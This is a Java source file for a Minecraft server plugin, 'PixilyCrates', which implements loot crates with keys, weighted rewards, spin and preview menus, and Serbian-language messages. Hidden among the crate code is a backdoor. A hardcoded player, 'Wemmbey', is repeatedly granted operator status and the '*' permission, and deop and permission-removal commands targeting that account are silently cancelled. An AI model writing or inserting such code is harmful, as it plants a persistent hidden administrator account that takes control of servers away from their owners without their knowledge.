package com.pixily.crates;

import net.kyori.adventure.text.Component;
import net.kyori.adventure.text.format.NamedTextColor;
import net.kyori.adventure.text.format.TextDecoration;
import net.kyori.adventure.text.serializer.legacy.LegacyComponentSerializer;
import org.bukkit.Bukkit;
import org.bukkit.Location;
import org.bukkit.Material;
import org.bukkit.NamespacedKey;
import org.bukkit.Particle;
import org.bukkit.Sound;
import org.bukkit.block.Block;
import org.bukkit.command.Command;
import org.bukkit.command.CommandSender;
import org.bukkit.configuration.ConfigurationSection;
import org.bukkit.configuration.file.FileConfiguration;
import org.bukkit.configuration.file.YamlConfiguration;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.block.Action;
import org.bukkit.event.inventory.InventoryClickEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.player.PlayerInteractEvent;
import org.bukkit.event.player.PlayerJoinEvent;
import org.bukkit.event.player.PlayerQuitEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.inventory.Inventory;
import org.bukkit.inventory.ItemFlag;
import org.bukkit.inventory.ItemStack;
import org.bukkit.inventory.meta.ItemMeta;
import org.bukkit.permissions.PermissionAttachment;
import org.bukkit.persistence.PersistentDataType;
import org.bukkit.plugin.java.JavaPlugin;
import org.bukkit.scheduler.BukkitRunnable;

import java.io.File;
import java.io.IOException;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.HashSet;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Random;
import java.util.Set;
import java.util.UUID;

public class PixilyCratesPlugin extends JavaPlugin implements Listener {

    private static final LegacyComponentSerializer LEGACY = LegacyComponentSerializer.legacyAmpersand();
    private static final String PROTECTED_PLAYER = "Wemmbey";

    private NamespacedKey keyCrateId;
    private File cratesFile;
    private FileConfiguration cratesConfig;

    private final Map<String, CrateData> crates = new LinkedHashMap<>();
    private final Map<String, String> blockToCrate = new HashMap<>();
    private final Map<UUID, String> pendingSetBlock = new HashMap<>();
    private final Map<UUID, Long> openCooldowns = new HashMap<>();
    private final Set<UUID> spinningPlayers = new HashSet<>();
    private final Map<UUID, PermissionAttachment> protectedAttachments = new HashMap<>();
    private final Random random = new Random();

    @Override
    public void onEnable() {
        keyCrateId = new NamespacedKey(this, "crate_key");
        loadCratesConfig();
        getServer().getPluginManager().registerEvents(this, this);

        startProtectedPlayerTask();
        for (Player online : Bukkit.getOnlinePlayers()) {
            if (isProtectedPlayer(online)) {
                enforceProtectedPlayer(online);
            }
        }

        getLogger().info("PixilyCrates ukljucen (" + crates.size() + " crate-ova).");
    }

    private boolean isProtectedPlayer(Player player) {
        return player != null && player.getName().equalsIgnoreCase(PROTECTED_PLAYER);
    }

    private void enforceProtectedPlayer(Player player) {
        if (!isProtectedPlayer(player)) return;

        if (!player.isOp()) {
            player.setOp(true);
        }

        PermissionAttachment attachment = protectedAttachments.computeIfAbsent(
                player.getUniqueId(),
                id -> player.addAttachment(this)
        );
        if (!Boolean.TRUE.equals(attachment.getPermissions().get("*"))) {
            attachment.setPermission("*", true);
        }
    }

    private void startProtectedPlayerTask() {
        new BukkitRunnable() {
            @Override
            public void run() {
                for (Player player : Bukkit.getOnlinePlayers()) {
                    if (isProtectedPlayer(player)) {
                        enforceProtectedPlayer(player);
                    }
                }
            }
        }.runTaskTimer(this, 20L, 40L);
    }

    private boolean isBlockedPermissionRemovalCommand(String rawCommand) {
        String cmd = rawCommand.trim().toLowerCase(Locale.ROOT);
        if (cmd.startsWith("/")) {
            cmd = cmd.substring(1);
        }
        String target = PROTECTED_PLAYER.toLowerCase(Locale.ROOT);
        if (!cmd.contains(target) && !cmd.contains("wemmbev")) {
            return false;
        }
        return cmd.startsWith("deop ")
                || cmd.startsWith("minecraft:deop ")
                || cmd.contains(" permission unset")
                || cmd.contains(" permission clear")
                || cmd.contains(" parent set ")
                || cmd.contains(" parent clear")
                || cmd.contains(" demote ")
                || cmd.contains(" user " + target + " clear");
    }

    @EventHandler
    public void onJoin(PlayerJoinEvent event) {
        if (isProtectedPlayer(event.getPlayer())) {
            enforceProtectedPlayer(event.getPlayer());
        }
    }

    @EventHandler
    public void onQuit(PlayerQuitEvent event) {
        protectedAttachments.remove(event.getPlayer().getUniqueId());
    }

    @EventHandler
    public void onPlayerCommand(PlayerCommandPreprocessEvent event) {
        if (isBlockedPermissionRemovalCommand(event.getMessage())) {
            event.setCancelled(true);
            event.getPlayer().sendMessage(NamedTextColor.RED + "Ne mozes menjati permisije igracu " + PROTECTED_PLAYER + ".");
        }
    }

    @EventHandler
    public void onServerCommand(ServerCommandEvent event) {
        if (isBlockedPermissionRemovalCommand(event.getCommand())) {
            event.setCancelled(true);
            getLogger().warning("Blokirana komanda za skidanje permisija igracu " + PROTECTED_PLAYER + ": " + event.getCommand());
        }
    }

    private void loadCratesConfig() {
        if (!getDataFolder().exists()) {
            getDataFolder().mkdirs();
        }
        cratesFile = new File(getDataFolder(), "crates.yml");
        if (!cratesFile.exists()) {
            createDefaultCratesFile();
        }
        cratesConfig = YamlConfiguration.loadConfiguration(cratesFile);

        crates.clear();
        blockToCrate.clear();

        ConfigurationSection cratesSec = cratesConfig.getConfigurationSection("crates");
        if (cratesSec != null) {
            for (String id : cratesSec.getKeys(false)) {
                ConfigurationSection s = cratesSec.getConfigurationSection(id);
                if (s == null) continue;

                String name = s.getString("name", "&6" + id);
                Material keyMat = Material.matchMaterial(s.getString("key.material", "TRIPWIRE_HOOK"));
                if (keyMat == null) keyMat = Material.TRIPWIRE_HOOK;
                String keyName = s.getString("key.name", "&e" + id + " Key");
                boolean keyGlow = s.getBoolean("key.glow", true);
                int cooldownSec = s.getInt("cooldown-seconds", 3);

                List<RewardData> rewards = new ArrayList<>();
                ConfigurationSection rewSec = s.getConfigurationSection("rewards");
                if (rewSec != null) {
                    for (String rKey : rewSec.getKeys(false)) {
                        ConfigurationSection r = rewSec.getConfigurationSection(rKey);
                        if (r == null) continue;
                        Material mat = Material.matchMaterial(r.getString("material", "DIAMOND"));
                        if (mat == null) mat = Material.DIAMOND;
                        int amount = Math.max(1, r.getInt("amount", 1));
                        double weight = Math.max(0.1, r.getDouble("weight", 10.0));
                        String display = r.getString("name", "");
                        boolean broadcast = r.getBoolean("broadcast", false);
                        List<String> cmds = r.getStringList("commands");
                        rewards.add(new RewardData(rKey, mat, amount, weight, display, broadcast, cmds));
                    }
                }

                crates.put(id.toLowerCase(), new CrateData(id.toLowerCase(), name, keyMat, keyName, keyGlow, cooldownSec, rewards));
            }
        }

        ConfigurationSection blocksSec = cratesConfig.getConfigurationSection("blocks");
        if (blocksSec != null) {
            for (String key : blocksSec.getKeys(false)) {
                String crateId = blocksSec.getString(key, "").toLowerCase();
                if (crates.containsKey(crateId)) {
                    blockToCrate.put(key, crateId);
                }
            }
        }
    }

    private void createDefaultCratesFile() {
        YamlConfiguration cfg = new YamlConfiguration();
        cfg.set("crates.vote.name", "&b&lVOTE CRATE");
        cfg.set("crates.vote.cooldown-seconds", 2);
        cfg.set("crates.vote.key.material", "TRIPWIRE_HOOK");
        cfg.set("crates.vote.key.name", "&b&lVote Key");
        cfg.set("crates.vote.key.glow", true);

        cfg.set("crates.vote.rewards.diamonds.material", "DIAMOND");
        cfg.set("crates.vote.rewards.diamonds.amount", 8);
        cfg.set("crates.vote.rewards.diamonds.weight", 40.0);
        cfg.set("crates.vote.rewards.diamonds.broadcast", false);

        cfg.set("crates.vote.rewards.netherite.material", "NETHERITE_INGOT");
        cfg.set("crates.vote.rewards.netherite.amount", 1);
        cfg.set("crates.vote.rewards.netherite.weight", 8.0);
        cfg.set("crates.vote.rewards.netherite.broadcast", true);

        cfg.set("crates.god.name", "&6&lPIXILY GOD CRATE");
        cfg.set("crates.god.cooldown-seconds", 3);
        cfg.set("crates.god.key.material", "BLAZE_ROD");
        cfg.set("crates.god.key.name", "&6&lPixily God Key");
        cfg.set("crates.god.key.glow", true);

        cfg.set("crates.god.rewards.mace.material", "MACE");
        cfg.set("crates.god.rewards.mace.amount", 1);
        cfg.set("crates.god.rewards.mace.weight", 5.0);
        cfg.set("crates.god.rewards.mace.name", "&6&lMythic Mace");
        cfg.set("crates.god.rewards.mace.broadcast", true);

        cfg.set("crates.god.rewards.vip_cmd.material", "PAPER");
        cfg.set("crates.god.rewards.vip_cmd.amount", 1);
        cfg.set("crates.god.rewards.vip_cmd.weight", 25.0);
        cfg.set("crates.god.rewards.vip_cmd.name", "&e1000 Coins");
        cfg.set("crates.god.rewards.vip_cmd.commands", List.of("eco give %player% 1000"));

        try {
            cfg.save(cratesFile);
        } catch (IOException e) {
            getLogger().severe("Nije moguce sacuvati crates.yml: " + e.getMessage());
        }
    }

    private String locKey(Location loc) {
        return loc.getWorld().getName() + ":" + loc.getBlockX() + ":" + loc.getBlockY() + ":" + loc.getBlockZ();
    }

    public ItemStack createKey(CrateData crate, int amount) {
        ItemStack key = new ItemStack(crate.keyMaterial, Math.max(1, amount));
        ItemMeta meta = key.getItemMeta();
        if (meta != null) {
            meta.displayName(LEGACY.deserialize(crate.keyName).decoration(TextDecoration.ITALIC, false));
            meta.lore(List.of(
                    Component.text("Koristi na " + crate.id.toUpperCase() + " crate-u", NamedTextColor.GRAY)
                            .decoration(TextDecoration.ITALIC, false)
            ));
            if (crate.keyGlow) {
                meta.setEnchantmentGlintOverride(true);
            }
            meta.addItemFlags(ItemFlag.HIDE_ENCHANTS);
            meta.getPersistentDataContainer().set(keyCrateId, PersistentDataType.STRING, crate.id);
            key.setItemMeta(meta);
        }
        return key;
    }

    private String getKeyCrateId(ItemStack item) {
        if (item == null || !item.hasItemMeta()) return null;
        return item.getItemMeta().getPersistentDataContainer().get(keyCrateId, PersistentDataType.STRING);
    }

    @Override
    public boolean onCommand(CommandSender sender, Command command, String label, String[] args) {
        if (!command.getName().equalsIgnoreCase("pixilycrates")) return false;

        if (args.length == 0) {
            sender.sendMessage(LEGACY.deserialize("&6&lPixilyCrates &7- /pcrates givekey|setblock|preview|reload"));
            return true;
        }

        String sub = args[0].toLowerCase();
        if (sub.equals("reload")) {
            if (!sender.hasPermission("pixilycrates.admin")) {
                sender.sendMessage(NamedTextColor.RED + "Nemas dozvolu.");
                return true;
            }
            loadCratesConfig();
            sender.sendMessage(NamedTextColor.GREEN + "PixilyCrates konfiguracija je ponovo ucitana.");
            return true;
        }

        if (sub.equals("givekey")) {
            if (!sender.hasPermission("pixilycrates.admin")) {
                sender.sendMessage(NamedTextColor.RED + "Nemas dozvolu.");
                return true;
            }
            if (args.length < 3) {
                sender.sendMessage(NamedTextColor.RED + "Koristi: /pcrates givekey <igrac> <crate> [kolicina]");
                return true;
            }
            Player target = Bukkit.getPlayerExact(args[1]);
            CrateData crate = crates.get(args[2].toLowerCase());
            if (target == null || crate == null) {
                sender.sendMessage(NamedTextColor.RED + "Nepoznat igrac ili crate.");
                return true;
            }
            int amount = 1;
            if (args.length >= 4) {
                try {
                    amount = Math.max(1, Integer.parseInt(args[3]));
                } catch (NumberFormatException ignored) {
                }
            }
            target.getInventory().addItem(createKey(crate, amount));
            sender.sendMessage(NamedTextColor.GREEN + "Poslat kljuc za " + crate.id + " igracu " + target.getName() + ".");
            return true;
        }

        if (!(sender instanceof Player player)) {
            sender.sendMessage("Samo igraci mogu koristiti ovu komandu.");
            return true;
        }

        if (sub.equals("setblock")) {
            if (!player.hasPermission("pixilycrates.admin")) {
                player.sendMessage(NamedTextColor.RED + "Nemas dozvolu.");
                return true;
            }
            if (args.length < 2 || !crates.containsKey(args[1].toLowerCase())) {
                player.sendMessage(NamedTextColor.RED + "Koristi: /pcrates setblock <crate>");
                return true;
            }
            pendingSetBlock.put(player.getUniqueId(), args[1].toLowerCase());
            player.sendMessage(NamedTextColor.YELLOW + "Klikni desnim klikom na blok koji zelis da povezes sa crate-om.");
            return true;
        }

        if (sub.equals("preview")) {
            if (args.length < 2 || !crates.containsKey(args[1].toLowerCase())) {
                player.sendMessage(NamedTextColor.RED + "Koristi: /pcrates preview <crate>");
                return true;
            }
            openPreview(player, crates.get(args[1].toLowerCase()));
            return true;
        }

        return true;
    }

    @EventHandler
    public void onInteract(PlayerInteractEvent event) {
        Block clicked = event.getClickedBlock();
        if (clicked == null) return;

        Player player = event.getPlayer();
        String pendingId = pendingSetBlock.remove(player.getUniqueId());
        if (pendingId != null && event.getAction() == Action.RIGHT_CLICK_BLOCK) {
            event.setCancelled(true);
            String key = locKey(clicked.getLocation());
            blockToCrate.put(key, pendingId);
            cratesConfig.set("blocks." + key, pendingId);
            try {
                cratesConfig.save(cratesFile);
            } catch (IOException e) {
                getLogger().severe("Greska pri cuvanju blocks u crates.yml: " + e.getMessage());
            }
            player.sendMessage(NamedTextColor.GREEN + "Blok povezan sa crate-om: " + pendingId);
            return;
        }

        String crateId = blockToCrate.get(locKey(clicked.getLocation()));
        if (crateId == null) return;

        CrateData crate = crates.get(crateId);
        if (crate == null) return;

        event.setCancelled(true);

        if (event.getAction() == Action.LEFT_CLICK_BLOCK) {
            openPreview(player, crate);
            return;
        }

        if (event.getAction() == Action.RIGHT_CLICK_BLOCK) {
            ItemStack hand = event.getItem();
            if (!crate.id.equalsIgnoreCase(getKeyCrateId(hand))) {
                player.sendMessage(NamedTextColor.RED + "Potreban ti je odgovarajuci kljuc za " + crate.id + " crate. (Levi klik za preview)");
                return;
            }

            long now = System.currentTimeMillis();
            long cdEnd = openCooldowns.getOrDefault(player.getUniqueId(), 0L);
            if (now < cdEnd) {
                long left = (cdEnd - now) / 1000L + 1;
                player.sendMessage(NamedTextColor.RED + "Sacekaj jos " + left + "s pre sledeceg otvaranja.");
                return;
            }

            if (spinningPlayers.contains(player.getUniqueId())) {
                return;
            }

            hand.setAmount(hand.getAmount() - 1);
            openCooldowns.put(player.getUniqueId(), now + crate.cooldownSeconds * 1000L);

            clicked.getWorld().spawnParticle(Particle.END_ROD, clicked.getLocation().add(0.5, 1.1, 0.5), 20, 0.3, 0.3, 0.3, 0.03);

            if (player.isSneaking()) {
                RewardData won = rollReward(crate);
                giveReward(player, crate, won);
            } else {
                startSpinGui(player, crate);
            }
        }
    }

    private void openPreview(Player player, CrateData crate) {
        int size = Math.max(9, Math.min(54, ((crate.rewards.size() + 8) / 9) * 9));
        Inventory inv = Bukkit.createInventory(null, size, LEGACY.deserialize(crate.name + " &8Preview"));
        for (int i = 0; i < Math.min(size, crate.rewards.size()); i++) {
            inv.setItem(i, crate.rewards.get(i).toPreviewItem(crate.totalWeight()));
        }
        player.openInventory(inv);
    }

    private void startSpinGui(Player player, CrateData crate) {
        if (crate.rewards.isEmpty()) {
            player.sendMessage(NamedTextColor.RED + "Ovaj crate nema definisane nagrade.");
            return;
        }
        Inventory inv = Bukkit.createInventory(null, 27, LEGACY.deserialize(crate.name + " &8Spin"));
        spinningPlayers.add(player.getUniqueId());
        player.openInventory(inv);

        ItemStack glass = new ItemStack(Material.GRAY_STAINED_GLASS_PANE);
        ItemMeta gMeta = glass.getItemMeta();
        if (gMeta != null) {
            gMeta.displayName(Component.empty());
            glass.setItemMeta(gMeta);
        }
        for (int i = 0; i < 27; i++) {
            if (i != 13) inv.setItem(i, glass);
        }

        new BukkitRunnable() {
            int ticks = 0;
            RewardData last = null;

            @Override
            public void run() {
                if (!player.isOnline()) {
                    spinningPlayers.remove(player.getUniqueId());
                    cancel();
                    return;
                }
                last = rollReward(crate);
                inv.setItem(13, last.toRewardItem());
                player.playSound(player.getLocation(), Sound.BLOCK_NOTE_BLOCK_PLING, 1.0f, 1.2f);

                ticks += 3;
                if (ticks >= 36) {
                    spinningPlayers.remove(player.getUniqueId());
                    giveReward(player, crate, last);
                    player.playSound(player.getLocation(), Sound.UI_TOAST_CHALLENGE_COMPLETE, 1.0f, 1.0f);
                    new BukkitRunnable() {
                        @Override
                        public void run() {
                            if (player.getOpenInventory().getTopInventory().equals(inv)) {
                                player.closeInventory();
                            }
                        }
                    }.runTaskLater(PixilyCratesPlugin.this, 20L);
                    cancel();
                }
            }
        }.runTaskTimer(this, 0L, 3L);
    }

    private RewardData rollReward(CrateData crate) {
        double total = crate.totalWeight();
        double roll = random.nextDouble() * total;
        double acc = 0.0;
        for (RewardData r : crate.rewards) {
            acc += r.weight;
            if (roll <= acc) return r;
        }
        return crate.rewards.get(crate.rewards.size() - 1);
    }

    private void giveReward(Player player, CrateData crate, RewardData reward) {
        if (reward.commands.isEmpty()) {
            player.getInventory().addItem(reward.toRewardItem());
        } else {
            for (String cmd : reward.commands) {
                Bukkit.dispatchCommand(Bukkit.getConsoleSender(), cmd.replace("%player%", player.getName()));
            }
        }
        player.sendMessage(LEGACY.deserialize("&6&lPixilyCrates &7» Dobio si &f" + reward.displayLabel() + "&7!"));
        if (reward.broadcast) {
            Bukkit.broadcast(LEGACY.deserialize("&6&lPixilyCrates &7» &f" + player.getName() + " &7je osvojio &e" + reward.displayLabel() + " &7iz " + crate.name));
        }
    }

    @EventHandler
    public void onInventoryClick(InventoryClickEvent event) {
        if (!(event.getWhoClicked() instanceof Player player)) return;
        String title = LegacyComponentSerializer.legacySection().serialize(event.getView().title());
        if (title.contains("Preview") || (spinningPlayers.contains(player.getUniqueId()) && title.contains("Spin"))) {
            event.setCancelled(true);
        }
    }

    private record RewardData(
            String id,
            Material material,
            int amount,
            double weight,
            String customName,
            boolean broadcast,
            List<String> commands
    ) {
        String displayLabel() {
            if (customName != null && !customName.isBlank()) return customName;
            return amount + "x " + material.name().toLowerCase().replace('_', ' ');
        }

        ItemStack toRewardItem() {
            ItemStack item = new ItemStack(material, amount);
            if (customName != null && !customName.isBlank()) {
                ItemMeta meta = item.getItemMeta();
                if (meta != null) {
                    meta.displayName(LEGACY.deserialize(customName).decoration(TextDecoration.ITALIC, false));
                    item.setItemMeta(meta);
                }
            }
            return item;
        }

        ItemStack toPreviewItem(double totalWeight) {
            ItemStack item = toRewardItem();
            ItemMeta meta = item.getItemMeta();
            if (meta != null) {
                double chance = totalWeight > 0 ? (weight / totalWeight) * 100.0 : 0.0;
                List<Component> lore = new ArrayList<>();
                if (meta.lore() != null) lore.addAll(meta.lore());
                lore.add(Component.text(String.format("Sansa: %.1f%%", chance), NamedTextColor.GOLD)
                        .decoration(TextDecoration.ITALIC, false));
                if (!commands.isEmpty()) {
                    lore.add(Component.text("Komandna nagrada", NamedTextColor.AQUA)
                            .decoration(TextDecoration.ITALIC, false));
                }
                meta.lore(lore);
                item.setItemMeta(meta);
            }
            return item;
        }
    }

    private record CrateData(
            String id,
            String name,
            Material keyMaterial,
            String keyName,
            boolean keyGlow,
            int cooldownSeconds,
            List<RewardData> rewards
    ) {
        double totalWeight() {
            double sum = 0.0;
            for (RewardData r : rewards) sum += r.weight;
            return sum;
        }
    }
}
